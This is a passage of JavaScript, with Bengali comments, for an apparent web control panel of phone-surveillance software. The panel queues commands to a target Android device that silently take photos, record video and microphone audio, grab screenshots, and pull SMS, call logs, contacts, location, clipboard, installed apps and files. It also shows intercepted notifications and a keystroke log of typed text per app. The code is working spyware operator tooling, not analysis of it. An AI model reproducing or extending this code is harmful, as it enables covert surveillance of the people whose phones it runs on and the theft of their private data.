  const galleryKey = () => `${state.device ? state.device.id : ''}|${state.kind}`;

  function rememberGallery() {
    if (!state.device) return;
    galleryCache.set(galleryKey(), {
      items: state.items,
      nextBefore: state.nextBefore,
      newestTs: state.newestTs,
      at: Date.now(),
    });
    if (galleryCache.size > 12) galleryCache.delete(galleryCache.keys().next().value);
  }

  /** গ্যালারিতে ঢোকার দরজা: আগে মনে রাখা ছবি সাথে সাথে দেখানো, তারপর শুধু নতুন খোঁজা। */
  function openGallery() {
    if (!state.device) return;
    const hit = galleryCache.get(galleryKey());
    if (hit && hit.items.length) {
      state.items = hit.items;
      state.nextBefore = hit.nextBefore;
      state.newestTs = hit.newestTs;
      state.freshIds = null;
      renderGallery();
      if (Date.now() - hit.at > 25000) pollGallery().catch(() => {});
    } else {
      state.items = [];
      state.nextBefore = null;
      state.newestTs = 0;
      state.freshIds = null;
      renderGallery();
      loadGallery(true, true).catch(() => {});
    }
    // ঢুকলেই ফোন নিজে নতুন ছবি/ভিডিও পাঠায় — সিঙ্কে চাপতে হয় না
    autoSync('gallery', $('gal-sync-status'));
  }

  async function loadGallery(reset, silent) {
    if (!state.device) return;
    const qs = galleryQs(!reset && state.nextBefore ? { before: state.nextBefore } : {});
    const data = await api('/api/media?' + qs.toString());
    const items = data.items || [];
    if (reset) {
      state.items = items;
      state.nextBefore = data.nextBefore;
      state.newestTs = items.length ? items[0].created_at : 0;
      state.freshIds = null;
    } else {
      const seen = new Set(state.items.map((i) => i.id));
      state.items = state.items.concat(items.filter((i) => !seen.has(i.id)));
      state.nextBefore = data.nextBefore;
    }
    renderGallery();
    rememberGallery();
    if (!silent && !reset) toast('আরও লোড হয়েছে');
  }

  /** লাইভ পোলিং: শুধু নতুন ফাইলগুলো চায় (after=...), তাই D1-এ কম চাপ পড়ে। */
  async function pollGallery() {
    if (!state.device || state.screen !== 'gallery') return;
    if (!state.newestTs) return loadGallery(true, true);
    const qs = galleryQs({ after: state.newestTs, limit: 100 });
    const data = await api('/api/media?' + qs.toString());
    const seen = new Set(state.items.map((i) => i.id));
    const items = (data.items || []).filter((i) => !seen.has(i.id));
    if (!items.length) return;
    state.items = items.concat(state.items);
    state.newestTs = items[0].created_at;
    state.freshIds = new Set(items.map((i) => i.id));
    renderGallery();
    rememberGallery();
    toast(`${items.length} টি নতুন ফাইল এসেছে`);
  }

  async function loadCamRecent() {
    if (!state.device) return;
    const qs = new URLSearchParams({ limit: '8', device: state.device.id });
    const data = await api('/api/media?' + qs.toString());
    state.camItems = data.items || [];
    renderCamRecent();
  }

  async function pollMic() {
    if (!state.device) return;
    if (!state.micItems.length) return loadMic();
    const qs = new URLSearchParams({
      limit: '50',
      kind: 'audio',
      device: state.device.id,
      after: String(state.micItems[0].created_at),
    });
    const data = await api('/api/media?' + qs.toString());
    const items = data.items || [];
    if (!items.length) return;
    state.micItems = items.concat(state.micItems);
    renderMic();
  }

  async function loadMic() {
    if (!state.device) return;
    const qs = new URLSearchParams({ limit: '40', kind: 'audio', device: state.device.id });
    const data = await api('/api/media?' + qs.toString());
    state.micItems = data.items || [];
    renderMic();
  }

  /** একটি টাইলের HTML (থাম্বনেইল + নাম + ডাউনলোড)। */
  function tileHtml(it) {
    const fresh = state.freshIds && state.freshIds.has(it.id) ? ' fresh' : '';
    const label = it.kind === 'photo' ? 'ছবি' : it.kind === 'video' ? 'ভিডিও' : 'অডিও';
    const dl = `<a class="tile-dl" href="#" data-dl="${esc(it.id)}" title="ডাউনলোড">⬇</a>`;

    if (it.kind === 'video' && !it.thumb_key && !thumbCache.get(it.id)) {
      return `<div class="tile audio-tile${fresh}">
        <span class="big">▶</span>
        <span class="dur">${esc(fmtTime(it.created_at))}</span>
        <span class="badge">ভিডিও</span>${dl}
      </div>`;
    }
    if (it.kind === 'audio') {
      return `<div class="tile audio-tile${fresh}">
        <span class="big">🎙️</span>
        <span class="dur">${esc(fmtDur(it.duration))}</span>
        <span class="badge">অডিও</span>${dl}
      </div>`;
    }

    const badge = it.kind === 'video' ? `▶ ${label}` : label;
    const tag = it.source === 'phone_gallery' ? ' · ফোন' : '';
    const src = thumbSrcFor(it);
    // থাম্বনেইল থাকলে শুধু সেটাই; না থাকলে প্লেসহোল্ডার — পুরো ছবি টানা হয় না
    const media = src
      ? `<img loading="lazy" decoding="async" src="${esc(src)}" alt="${esc(label)}" onerror="this.style.opacity=0.2">`
      : `<div class="tile-need" data-need="${esc(it.id)}"><span class="ph">${it.kind === 'video' ? '▶' : '🖼'}</span></div>`;
    return `<div class="tile${fresh}">
      ${media}
      <span class="badge">${badge}${tag}</span>
      <span class="time">${esc(fmtTime(it.created_at))}</span>${dl}
    </div>`;
  }

  function cellHtml(it) {
    const name = it.name || (it.kind === 'photo' ? 'ছবি' : it.kind === 'video' ? 'ভিডিও' : 'অডিও');
    return `<div class="cell" data-id="${esc(it.id)}">
      ${tileHtml(it)}
      <div class="cell-name" title="${esc(name)}">${esc(name)}</div>
    </div>`;
  }

  function renderGallery() {
    $('gal-empty').classList.toggle('hidden', state.items.length > 0);
    $('btn-load-more').classList.toggle('hidden', !state.nextBefore);
    $('gal-count').textContent = state.items.length ? `${state.items.length} টি` : '';
    $('gal-grid').innerHTML = state.items.map(cellHtml).join('');
    hydrateThumbs($('gal-grid'));
  }

  function renderCamRecent() {
    $('cam-empty').classList.toggle('hidden', state.camItems.length > 0);
    $('cam-count').textContent = state.camItems.length ? `${state.camItems.length} টি` : '';
    $('cam-grid').innerHTML = state.camItems.map(cellHtml).join('');
    hydrateThumbs($('cam-grid'));
  }

  function renderMic() {
    $('mic-empty').classList.toggle('hidden', state.micItems.length > 0);
    $('mic-count').textContent = state.micItems.length ? `${state.micItems.length} টি` : '';
    $('mic-list').innerHTML = state.micItems
      .map(
        (it) => `<div class="mic-row" data-id="${esc(it.id)}">
          <span class="mic-play">▶</span>
          <span class="mic-main">
            <span class="mic-time">${esc(fmtTime(it.created_at))} · ${esc(fmtDur(it.duration))}</span>
            <span class="mic-sub muted small">${it.camera === 'front' ? 'সামনের মাইক' : 'শুনতে চাপ দিন'}</span>
          </span>
          <a class="btn ghost small" href="#" data-dl="${esc(it.id)}">⬇</a>
        </div>`,
      )
      .join('');
  }

  /* ─────────────────────── ফাইল আনা / প্রিভিউ / রিলিজ ─────────────────────── */

  async function ensureFull(item) {
    if (item.file_status === 'full') return true;
    if (item.source !== 'phone_gallery') return true;

    const res = await api('/api/media/' + item.id + '/fetch', { method: 'POST' });
    if (res.status === 'full') {
      item.file_status = 'full';
      return true;
    }

    const deadline = Date.now() + 120000;
    while (Date.now() < deadline) {
      await new Promise((r) => setTimeout(r, 2000));
      try {
        const meta = await api('/api/media/' + item.id + '/meta');
        if (meta.file_status === 'full') {
          item.file_status = 'full';
          return true;
        }
      } catch {
        /* আবার চেষ্টা */
      }
    }
    return false;
  }

  function releaseIfGallery(item) {
    if (!item || item.source !== 'phone_gallery' || item.file_status !== 'full') return;
    item.file_status = 'thumb';
    api('/api/media/' + item.id + '/release', { method: 'POST' }).catch(() => {});
  }

  async function downloadItem(item) {
    try {
      const ok = await ensureFull(item);
      if (!ok) return toast('ফোন সাড়া দেয়নি — অনলাইন কিনা দেখুন');
      const a = document.createElement('a');
      a.href = mediaUrl(item) + '?dl=1';
      a.download = item.name || `${item.kind}-${item.id}`;
      document.body.appendChild(a);
      a.click();
      a.remove();
      toast('ডাউনলোড শুরু হয়েছে');
      if (item.source === 'phone_gallery') setTimeout(() => releaseIfGallery(item), 20000);
    } catch (e) {
      toast(e.message);
    }
  }

  function findItem(id) {
    return (
      state.items.find((i) => i.id === id) ||
      state.camItems.find((i) => i.id === id) ||
      state.micItems.find((i) => i.id === id) ||
      state.shots.find((i) => i.id === id) ||
      null
    );
  }

  /* ─────────────────────────────── lightbox ─────────────────────────────── */

  function paintMedia(item) {
    const box = $('lb-media');
    const src = mediaUrl(item) + '?v=' + Date.now();
    if (item.kind === 'photo') {
      const hit = photoCache.get(item.id);
      box.innerHTML = `<img src="${esc(hit || src)}" alt="ছবি">`;
    } else if (item.kind === 'video') {
      box.innerHTML = `<video src="${esc(src)}" controls autoplay playsinline></video>`;
    } else {
      box.innerHTML = `<audio src="${esc(src)}" controls autoplay></audio>`;
    }
  }

  async function openLightbox(item) {
    state.lbItem = item;
    const box = $('lb-media');

    const parts = [fmtTime(item.created_at), fmtBytes(item.size)];
    if (item.duration) parts.push(fmtDur(item.duration));
    if (item.camera) parts.push(item.camera === 'front' ? 'সামনের ক্যামেরা' : 'পেছনের ক্যামেরা');
    if (item.source === 'phone_gallery') parts.push('ফোন গ্যালারি');
    $('lb-info').textContent = parts.join(' · ');
    $('lb-download').href = mediaUrl(item) + '?dl=1';
    $('lb-download').setAttribute('download', item.name || `${item.kind}-${item.id}`);
    $('lb-delete').dataset.id = item.id;
    $('lightbox').classList.remove('hidden');

    if (item.source === 'phone_gallery' && item.kind !== 'audio' && item.file_status !== 'full') {
      box.innerHTML = `<div class="lb-loading"><span class="spinner"></span> ফোন থেকে আসল ফাইল আনা হচ্ছে…</div>`;
      try {
        const ok = await ensureFull(item);
        if (!ok) {
          box.innerHTML = `<div class="lb-loading">ফোন সাড়া দেয়নি। ফোনটার সার্ভিস চালু আছে তো?</div>`;
          return;
        }
        if (state.lbItem !== item) return;
        paintMedia(item);
      } catch (e) {
        box.innerHTML = `<div class="lb-loading">${esc(e.message)}</div>`;
      }
    } else {
      paintMedia(item);
    }
  }

  function closeLightbox() {
    const item = state.lbItem;
    $('lightbox').classList.add('hidden');
    $('lb-media').innerHTML = '';
    state.lbItem = null;
    releaseIfGallery(item);
  }

  async function deleteItem() {
    const id = $('lb-delete').dataset.id;
    if (!id) return;
    if (!confirm('এই ফাইলটা ডিলিট করবেন?')) return;
    try {
      await api('/api/media/' + encodeURIComponent(id), { method: 'DELETE' });
      closeLightbox();
      toast('ডিলিট হয়েছে');
      const load = state.screen === 'gallery' ? () => loadGallery(true, true) : state.screen === 'mic' ? loadMic : loadCamRecent;
      await load();
      loadDevices(true).catch(() => {});
    } catch (e) {
      toast('ডিলিট হয়নি: ' + e.message);
    }
  }

  /* ─────────────────────────────── কমান্ড ─────────────────────────────── */

  /* অটো-সিঙ্ক: অ্যাপে ঢুকলেই ফোন থেকে টেনে আনা — একই অ্যাপে বারবার নয়। */
  const AUTO_SYNC_GAP = 300000;
  const autoAt = {};

  function autoSync(kind, statusEl, payload, force) {
    if (!state.device) return null;
    if (state.device.online === false) {
      if (statusEl) statusEl.textContent = 'ফোন অফলাইন — এখন সিঙ্ক হচ্ছে না';
      return null;
    }
    // একই সিঙ্ক আগেই চলছে/অপেক্ষায় আছে — আবার পাঠিয়ে সারি ভারী করা হয় না
    if (activeJob(kind, payload)) return null;
    const now = Date.now();
    if (!force && now - (autoAt[kind] || 0) < AUTO_SYNC_GAP) return null;
    autoAt[kind] = now;
    return sendCommand(kind, 'back', kind === 'gallery' ? 1 : 0, statusEl, payload, { silent: true });
  }

  /* ─────────────────────────── কমান্ডের সারি ───────────────────────────
     আগে একসাথে দুটো কমান্ড পাঠালে একটা হারিয়ে যেত (একই poller বন্ধ হয়ে যেত)।
     এখন প্রতিটা কমান্ড আলাদা করে মনে রাখা হয় — কোনটা চলছে, কোনটা ফোনের
     অন্য কাজের পরে অপেক্ষা করছে, সবই দেখা যায় আর কিছুই হারায় না। */

  const jobKeyOf = (type, payload) => type + '|' + (payload ? JSON.stringify(payload) : '');

  function activeJob(type, payload) {
    const key = jobKeyOf(type, payload || null);
    for (const job of state.jobs.values()) if (job.key === key) return job;
    return null;
  }

  async function sendCommand(type, camera, duration, statusEl, payload, opts = {}) {
    if (!state.device) return null;
    const quiet = !!opts.silent;
    const key = jobKeyOf(type, payload || null);
    const same = activeJob(type, payload);
    if (same) {
      if (statusEl) statusEl.textContent = 'এই কাজটা এখনো চলছে…';
      return null;
    }
    try {
      const body = { type, camera, duration, deviceId: state.device.id };
      if (payload) body.payload = payload;
      const cmd = await api('/api/commands', { method: 'POST', json: body });
      if (statusEl) {
        statusEl.textContent = quiet ? 'সিঙ্ক হচ্ছে…' : 'কমান্ড পাঠানো হয়েছে — ফোনের সাড়ার অপেক্ষা…';
      }
      if (!quiet) toast('কমান্ড পাঠানো হয়েছে');
      watchCommand(cmd.id, statusEl, Object.assign({}, opts, { type, key }));
      return cmd;
    } catch (e) {
      if (statusEl) statusEl.textContent = 'পাঠানো যায়নি';
      if (!quiet) toast('পাঠানো যায়নি: ' + e.message);
      return null;
    }
  }

  function watchCommand(id, statusEl, opts = {}) {
    if (!statusEl) statusEl = document.createElement('span');
    state.jobs.set(id, {
      statusEl,
      quiet: !!opts.silent,
      type: opts.type || '',
      key: opts.key || '',
      startedAt: Date.now(),
    });
    startJobPoll();
  }

  function startJobPoll() {
    if (state.jobTimer) return;
    state.jobTimer = setInterval(pollJobs, 2500);
    pollJobs();
  }

  function stopJobPoll() {
    if (!state.jobTimer) return;
    clearInterval(state.jobTimer);
    state.jobTimer = null;
  }

  async function pollJobs() {
    if (!state.device) {
      state.jobs.clear();
      stopJobPoll();
      return;
    }
    if (!state.jobs.size) {
      stopJobPoll();
      return;
    }
    let items = [];
    try {
      const data = await api('/api/commands?limit=12&device=' + encodeURIComponent(state.device.id));
      items = data.items || [];
    } catch {
      return;
    }
    const running = items.find((c) => c.status === 'running') || null;
    // সারির মাথায় যেটা আছে (pending) — বোঝাতে পারে ফোন ওটাই নিচ্ছে
    for (const [id, job] of Array.from(state.jobs)) {
      const cmd = items.find((c) => c.id === id);
      if (!cmd) {
        if (Date.now() - job.startedAt > 12 * 60 * 1000) {
          finishJob(id, job, { status: 'failed', error: 'সাড়া পাওয়া যায়নি' });
        }
        continue;
      }
      if (cmd.status === 'done' || cmd.status === 'failed' || cmd.status === 'cancelled') {
        finishJob(id, job, cmd);
      } else if (cmd.status === 'running') {
        job.statusEl.textContent = 'ফোন কাজ করছে…';
      } else if (running && running.id !== id) {
        job.statusEl.textContent = 'ফোন এখন অন্য কাজ করছে — ওটা শেষ হলেই হবে';
      } else {
        job.statusEl.textContent = 'অপেক্ষায় আছে — ফোন নিচ্ছে…';
      }
    }
    if (!state.jobs.size) stopJobPoll();
  }

  function finishJob(id, job, cmd) {
    state.jobs.delete(id);
    const el = job.statusEl;
    const type = cmd.type || job.type || '';
    const ok = cmd.status === 'done';
    if (type === 'photo' || type === 'video' || type === 'screenshot') {
      const snap = $('btn-snap');
      if (snap) snap.disabled = false;
    }
    if (!ok) {
      el.textContent = 'ব্যর্থ: ' + (cmd.error || cmd.status || 'failed');
      if (el === $('wp-status')) $('btn-wallpaper').disabled = false;
      if (el === $('spk-status')) $('btn-speak').disabled = false;
      if (!job.quiet) toast('কমান্ড ব্যর্থ: ' + (cmd.error || cmd.status));
      return;
    }
    if (el === $('wp-status')) {
      el.textContent = 'সেট হয়ে গেছে ✅';
      $('btn-wallpaper').disabled = false;
      toast('ফোনের ওয়ালপেপার বদলে গেছে');
    } else if (el === $('spk-status')) {
      el.textContent = 'শেষ ✅';
      $('btn-speak').disabled = false;
      toast('ফোনে অডিও শেষ হয়েছে');
    } else {
      el.textContent = job.quiet ? 'সিঙ্ক শেষ ✅' : 'সম্পন্ন ✅';
      if (!job.quiet) toast(type === 'photo' ? 'ছবি চলে এসেছে' : 'ফোন কাজ শেষ করেছে');
      refreshAfterJob(type);
    }
  }

  let jobRefreshAt = 0;

  /** काम শেষ হলে শুধু দরকারি স্ক্রিনটাই আপডেট — সব স্ক্রিন নয়। */
  function refreshAfterJob(type) {
    if (state.screen === 'gallery') {
      if (type === 'gallery' || type === 'photo' || type === 'video') loadGallery(true, true).catch(() => {});
      else pollGallery().catch(() => {});
    }
    if (state.screen === 'camera') loadCamRecent().catch(() => {});
    if (state.screen === 'mic') loadMic().catch(() => {});
    if (state.screen === 'shot') loadShots().catch(() => {});
    if (state.screen === 'keys') loadKeys(true).catch(() => {});
    if (state.screen === 'files' && type === 'files') loadFiles(true).catch(() => {});
    if (['calls', 'contacts', 'sms', 'location', 'clipboard', 'apps'].includes(state.screen)) {
      loadDirectory().catch(() => {});
    }
    if (Date.now() - jobRefreshAt > 4000) {
      jobRefreshAt = Date.now();
      loadDevices(true).catch(() => {});
    }
  }

  /* ──────────────────────────── ওয়ালপেপার ──────────────────────────── */

  function resetWallpaperForm() {
    state.wpFile = null;
    $('wp-file').value = '';
    $('wp-pick-text').textContent = 'নিজের ছবি বেছে নিন';
    $('wp-preview').classList.add('hidden');
    $('wp-preview').removeAttribute('src');
    $('wp-placeholder').classList.remove('hidden');
    document.querySelectorAll('#wp-presets .wp-preset').forEach((x) => x.classList.remove('active'));
    $('btn-wallpaper').disabled = true;
    $('wp-status').textContent = '';
  }

  /* ২০২৬-স্টাইল গ্রেডিয়েন্ট ওয়ালপেপার — ব্রাউজারেই বানানো, কোনো ইন্টারনেট লাগে না। */
  const WP_PRESETS = [
    ['#5b7cff', '#8f4dff', '#1b1030'],
    ['#ff8a4c', '#ff3d77', '#2a0b1c'],
    ['#25d0a6', '#2f7bff', '#041a24'],
    ['#f7c948', '#ff6b3d', '#1d1206'],
  ];

  function gradientWallpaperFile(i) {
    return new Promise((resolve, reject) => {
      const [c1, c2, c3] = WP_PRESETS[i] || WP_PRESETS[0];
      const w = 1080;
      const h = 2400;
      const canvas = document.createElement('canvas');
      canvas.width = w;
      canvas.height = h;
      const g = canvas.getContext('2d');
      const base = g.createLinearGradient(0, 0, w * 0.4, h);
      base.addColorStop(0, c3);
      base.addColorStop(1, '#05040a');
      g.fillStyle = base;
      g.fillRect(0, 0, w, h);
      const glow = (x, y, r, color, alpha) => {
        const rg = g.createRadialGradient(x, y, 0, x, y, r);
        rg.addColorStop(0, color);
        rg.addColorStop(1, 'rgba(0,0,0,0)');
        g.globalAlpha = alpha;
        g.fillStyle = rg;
        g.fillRect(0, 0, w, h);
        g.globalAlpha = 1;
      };
      glow(w * 0.18, h * 0.12, w * 0.9, c1, 0.95);
      glow(w * 0.98, h * 0.32, w * 0.85, c2, 0.8);
      glow(w * 0.45, h * 0.96, w * 0.95, c2, 0.55);
      canvas.toBlob(
        (blob) => {
          if (!blob) return reject(new Error('ছবি তৈরি হয়নি'));
          resolve(new File([blob], `wallpaper-${i + 1}.jpg`, { type: 'image/jpeg' }));
        },
        'image/jpeg',
        0.92,
      );
    });
  }

  async function applyWallpaper() {
    const file = state.wpFile;
    if (!file || !state.device) return;
    const btn = $('btn-wallpaper');
    btn.disabled = true;
    $('wp-status').textContent = 'পাঠানো হচ্ছে…';
    try {
      const res = await fetch(
        state.server + '/api/wallpaper?device=' + encodeURIComponent(state.device.id),
        {
          method: 'POST',
          headers: { 'content-type': file.type || 'image/jpeg' },
          body: file,
        },
      );
      const data = await res.json().catch(() => null);
      if (!res.ok) throw new Error((data && (data.message || data.error)) || `HTTP ${res.status}`);
      $('wp-status').textContent = 'ফোনের সাড়ার অপেক্ষা…';
      toast('ছবি পাঠানো হয়েছে — ফোনে সেট হচ্ছে');
      watchCommand(data.id, $('wp-status'));
    } catch (e) {
      $('wp-status').textContent = '';
      toast('পাঠানো যায়নি: ' + e.message);
      btn.disabled = false;
    }
  }

  /* ──────────────────────────── কথা বলা ──────────────────────────── */

  function resetSpeechForm() {
    state.spkFile = null;
    $('spk-file').value = '';
    $('spk-pick-text').textContent = '🗣️ অডিও বেছে নিন';
    const p = $('spk-preview');
    p.pause();
    p.classList.add('hidden');
    p.removeAttribute('src');
    $('btn-speak').disabled = true;
    $('spk-status').textContent = '';
  }

  async function applySpeech() {
    const file = state.spkFile;
    if (!file || !state.device) return;
    const btn = $('btn-speak');
    btn.disabled = true;
    $('spk-status').textContent = 'পাঠানো হচ্ছে…';
    try {
      const res = await fetch(
        state.server + '/api/speak?device=' + encodeURIComponent(state.device.id),
        {
          method: 'POST',
          headers: { 'content-type': file.type || 'audio/mpeg' },
          body: file,
        },
      );
      const data = await res.json().catch(() => null);
      if (!res.ok) throw new Error((data && (data.message || data.error)) || `HTTP ${res.status}`);
      $('spk-status').textContent = 'ফোনে বাজছে…';
      toast('অডিও পাঠানো হয়েছে — ফোনে বাজছে');
      watchCommand(data.id, $('spk-status'));
    } catch (e) {
      $('spk-status').textContent = '';
      toast('পাঠানো যায়নি: ' + e.message);
      btn.disabled = false;
    }
  }

  /* ──────────────────────────── ভলিউম ──────────────────────────── */

  async function applyVolume() {
    const level = Number($('vol-range').value);
    $('vol-status').textContent = '';
    await sendCommand('volume', 'back', 0, $('vol-status'), { level });
  }

  /* ──────────────────────────── নোটিফিকেশন ──────────────────────────── */

  async function loadNotifications(silent) {
    if (!state.device) return;
    const q = ($('notif-q').value || '').trim();
    const qs = new URLSearchParams({ limit: '100', device: state.device.id });
    if (q) qs.set('q', q);
    const data = await api('/api/notifications?' + qs.toString());
    const items = data.items || [];

    if (state.notifBaseline === undefined) state.notifBaseline = Date.now();
    const fresh = items.filter((i) => i.posted_at >= state.notifBaseline).length;

    $('notif-count').textContent = fresh ? `${items.length} টি · ${fresh} নতুন` : items.length ? `${items.length} টি` : '';
    $('notif-empty').classList.toggle('hidden', items.length > 0);

    $('notif-list').innerHTML = items
      .map((it) => {
        const isNew = it.posted_at >= state.notifBaseline;
        return `<div class="notif-item${isNew ? ' fresh' : ''}">
          <div class="notif-top">
            <span class="notif-app">${esc(it.app_label || it.package || '')}</span>
            <span class="notif-time">${esc(fmtAgo(it.posted_at))}</span>
          </div>
          ${it.title ? `<div class="notif-title">${esc(it.title)}</div>` : ''}
          ${it.body ? `<div class="notif-body">${esc(it.body)}</div>` : ''}
        </div>`;
      })
      .join('');

    if (!silent && !items.length && q) toast('কিছু পাওয়া যায়নি');
  }

  /* ─────────────────────────────── কী লগ ─────────────────────────────── */

  async function loadKeys(reset) {
    if (!state.device) return;
    const qs = new URLSearchParams({ limit: '50', device: state.device.id });
    if (!reset && state.keysNextBefore) qs.set('before', String(state.keysNextBefore));
    const data = await api('/api/keys?' + qs.toString());
    const items = data.items || [];
    if (reset) {
      state.keys = items;
      state.keysNextBefore = data.nextBefore || null;
      state.keysNewestTs = items.length ? items[0].createdAt : 0;
    } else {
      state.keys = state.keys.concat(items);
      state.keysNextBefore = data.nextBefore || null;
      if (items.length) state.keysNewestTs = items[0].createdAt;
    }
    renderKeys();
    if (!reset && !items.length) toast('আরও লোড হয়েছে');
  }

  /** লাইভ পোলিং: শুধু নতুন কী লগ আসলে চায় (after=...)। */
  async function pollKeys() {
    if (!state.device || state.screen !== 'keys') return;
    if (!state.keysNewestTs) return loadKeys(true);
    const qs = new URLSearchParams({
      limit: '50',
      device: state.device.id,
      after: String(state.keysNewestTs),
    });
    const data = await api('/api/keys?' + qs.toString());
    const items = data.items || [];
    if (!items.length) return;
    state.keys = items.concat(state.keys.filter((k) => k.createdAt < items[items.length - 1].createdAt));
    state.keysNewestTs = items[0].createdAt;
    state.keysNextBefore = data.nextBefore || null;
    renderKeys();
    toast(`${items.length} টি নতুন কী লগ এসেছে`);
  }

  /** কী-লগ বাটনের লেখা বর্তমান অবস্থার সাথে মিলিয়ে দিই। */
  function paintKeysBtn() {
    const b = $('btn-keys');
    if (!b) return;
    b.textContent = state.keysCapturing ? 'বন্ধ' : 'চালু';
    b.disabled = false;
  }

  function renderKeys() {
    const q = ($('keys-q').value || '').trim().toLowerCase();
    const rows = (state.keys || []).filter(
      (k) =>
        !q ||
        String(k.text || '').toLowerCase().includes(q) ||
        String(k.app || '').toLowerCase().includes(q),
    );
    $('keys-empty').classList.toggle('hidden', rows.length > 0);
    $('keys-count').textContent = rows.length ? `${rows.length} টি` : '';
    $('keys-list').innerHTML = rows
      .map(
        (k) => `<div class="dir-row${k.sent ? ' sent' : ''}">
          <span class="dir-avatar">🔑</span>
          <span class="dir-main">
            <span class="dir-name">${esc(k.app || 'অজানা অ্যাপ')}</span>
            <span class="dir-sub">${esc(k.text)}</span>
          </span>
          <span class="dir-meta">${k.sent ? '✅ Sent · ' : ''}${esc(fmtAgo(k.createdAt || 0))}</span>
        </div>`,
      )
      .join('');
  }

  /* ─────────────────────────────── polling ─────────────────────────────── */

  /* রিয়েল-টাইম রাখতে হলেও ডাটাবেসে ভারী চাপ নয়: প্রতিটা জিনিসের নিজের
     বিরতি আছে, ট্যাব লুকানো থাকলে কিছুই যায় না, আর বন্ধুর পথে শুধু
     after= দিয়ে নতুনগুলোই পড়া হয়। */
  const pollAt = {};

  function due(key, ms) {
    const now = Date.now();
    if (now - (pollAt[key] || 0) < ms) return false;
    pollAt[key] = now;
    return true;
  }

  function startPolling() {
    clearInterval(state.timer);
    state.timer = setInterval(async () => {
      if (document.hidden) return;
      try {
        const inside = !!state.device && state.screen !== 'launcher';
        if (due('devices', inside ? 45000 : 20000)) await loadDevices(true);
        if (!state.device) return;
        if (state.jobs.size) return; // কাজ চলার সময় বাড়তি পোলিং নয়
        if (state.screen === 'gallery' && due('gallery', 20000)) await pollGallery();
        if (state.screen === 'camera' && due('cam', 30000)) await loadCamRecent();
        if (state.screen === 'mic' && due('mic', 30000)) await pollMic();
        if (state.screen === 'notif' && due('notif', 25000)) await loadNotifications(true);
        if (state.screen === 'keys' && due('keys', 25000)) await pollKeys();
      } catch {
        /* offline — ignore */
      }
    }, 8000);
  }

  /* ─────────────────────────────── boot / wire ─────────────────────────────── */

  function guessServer() {
    const baked = (window.GHORCAM_API || '').trim().replace(/\/+$/, '');
    if (baked) return baked;
    const saved = (localStorage.getItem(LS.server) || '').trim().replace(/\/+$/, '');
    if (saved) return saved;
    if (location.protocol.startsWith('http')) return location.origin;
    return '';
  }

  let notifSearchTimer = null;

  /* ─────────────────────── ক্যামেরা ঘোরানো (ফ্লিপ) ───────────────────────
     আগে ফ্লিপ বাটনে চাপলেই ছবি উঠে যেত (ফ্লিপ নয়)। এখন ফ্লিপ শুধু
     সামনে/পিছনে বদলায়, আর ছবি ওঠে শাটার বাটনে চাপলে — আসল ক্যামেরার মতো। */

  function setCam(cam) {
    state.cam = cam === 'front' ? 'front' : 'back';
    const pill = $('vf-pill');
    if (pill) {
      pill.textContent = state.cam === 'front' ? 'লাইভ · সামনের ক্যামেরা' : 'লাইভ · পেছনের ক্যামেরা';
    }
    const flip = $('btn-flip');
    if (flip) {
      flip.classList.add('spun');
      setTimeout(() => flip.classList.remove('spun'), 430);
    }
  }

  function wire() {
    $('btn-back').addEventListener('click', goBack);
    $('btn-home-refresh').addEventListener('click', () => {
      toast('তালিকা রিফ্রেশ হচ্ছে…');
      loadDevices(true).catch((e) => toast('রিফ্রেশ হয়নি: ' + e.message));
    });
    document.querySelectorAll('[data-back]').forEach((b) => b.addEventListener('click', showLauncher));

    $('device-list').addEventListener('click', (e) => {
      const card = e.target.closest('.device-card');
      if (card) openDevice(card.dataset.id);
    });

    document.querySelectorAll('.app-icon').forEach((b) =>
      b.addEventListener('click', () => switchScreen(b.dataset.screen)),
    );

    document.querySelectorAll('[data-act="photo"]').forEach((b) =>
      b.addEventListener('click', () => sendCommand('photo', b.dataset.cam, 0, $('cmd-status'))),
    );
    $('btn-flip').addEventListener('click', () => {
      setCam(state.cam === 'front' ? 'back' : 'front');
      toast(state.cam === 'front' ? 'সামনের ক্যামেরা' : 'পেছনের ক্যামেরা', 1400);
    });
    $('btn-snap').addEventListener('click', async () => {
      const btn = $('btn-snap');
      if (btn.disabled) return;
      btn.disabled = true;
      const cmd = await sendCommand('photo', state.cam, 0, $('cmd-status'));
      if (!cmd) btn.disabled = false;
    });
    $('btn-video').addEventListener('click', () =>
      sendCommand('video', state.cam, Number($('in-video-dur').value), $('cmd-status')),
    );
    $('btn-audio').addEventListener('click', () =>
      sendCommand('audio', 'back', Number($('in-audio-dur').value), $('mic-status')),
    );
    $('btn-shot').addEventListener('click', () => sendCommand('screenshot', 'back', 0, $('shot-status')));
    $('btn-calls').addEventListener('click', () => sendCommand('calllog', 'back', 0, $('calls-status')));
    $('btn-contacts').addEventListener('click', () => sendCommand('contacts', 'back', 0, $('contacts-status')));
    $('btn-vibrate').addEventListener('click', () => sendCommand('vibrate', 'back', 0, $('vib-status')));
    $('btn-volume').addEventListener('click', () => applyVolume());
    $('btn-sms').addEventListener('click', () => sendCommand('sms', 'back', 0, $('sms-status')));
    $('btn-location').addEventListener('click', () => sendCommand('location', 'back', 0, $('loc-status')));
    $('sms-q').addEventListener('input', renderSms);
    $('apps-q').addEventListener('input', renderApps);

    $('btn-files').addEventListener('click', () =>
      autoSync('files', $('files-status'), { dir: state.files.dir || '/storage/emulated/0' }, true),
    );
    $('files-up').addEventListener('click', () => {
      if (!state.files.parent) return;
      sendCommand('files', 'back', 0, $('files-status'), { dir: state.files.parent });
    });
    $('files-list').addEventListener('click', (e) => {
      const open = e.target.closest('[data-open]');
      if (open) {
        openFolder(open.dataset.open);
        return;
      }
      const get = e.target.closest('[data-get]');
      if (get) fetchFile(get.dataset.get);
    });
    $('files-saved').addEventListener('click', (e) => {
      const dl = e.target.closest('[data-dl]');
      if (!dl) return;
      const item = state.savedFiles.find((i) => i.id === dl.dataset.dl);
      if (item) downloadItem(item);
    });
    $('btn-clipboard').addEventListener('click', () =>
      sendCommand('clipboard', 'back', 0, $('clip-status')),
    );
    $('btn-apps').addEventListener('click', () => sendCommand('apps', 'back', 0, $('apps-status')));

    $('clip-copy').addEventListener('click', async () => {
      const text = $('clip-copy').dataset.text || '';
      if (!text) return;
      try {
        await navigator.clipboard.writeText(text);
        toast('কপি হয়েছে');
      } catch (e) {
        toast('কপি করা যায়নি');
      }
    });

    $('apps-list').addEventListener('click', async (e) => {
      const b = e.target.closest('[data-pkg]');
      if (!b) return;
      try {
        await navigator.clipboard.writeText(b.dataset.pkg || '');
        toast('প্যাকেজ কপি হয়েছে: ' + (b.dataset.pkg || ''));
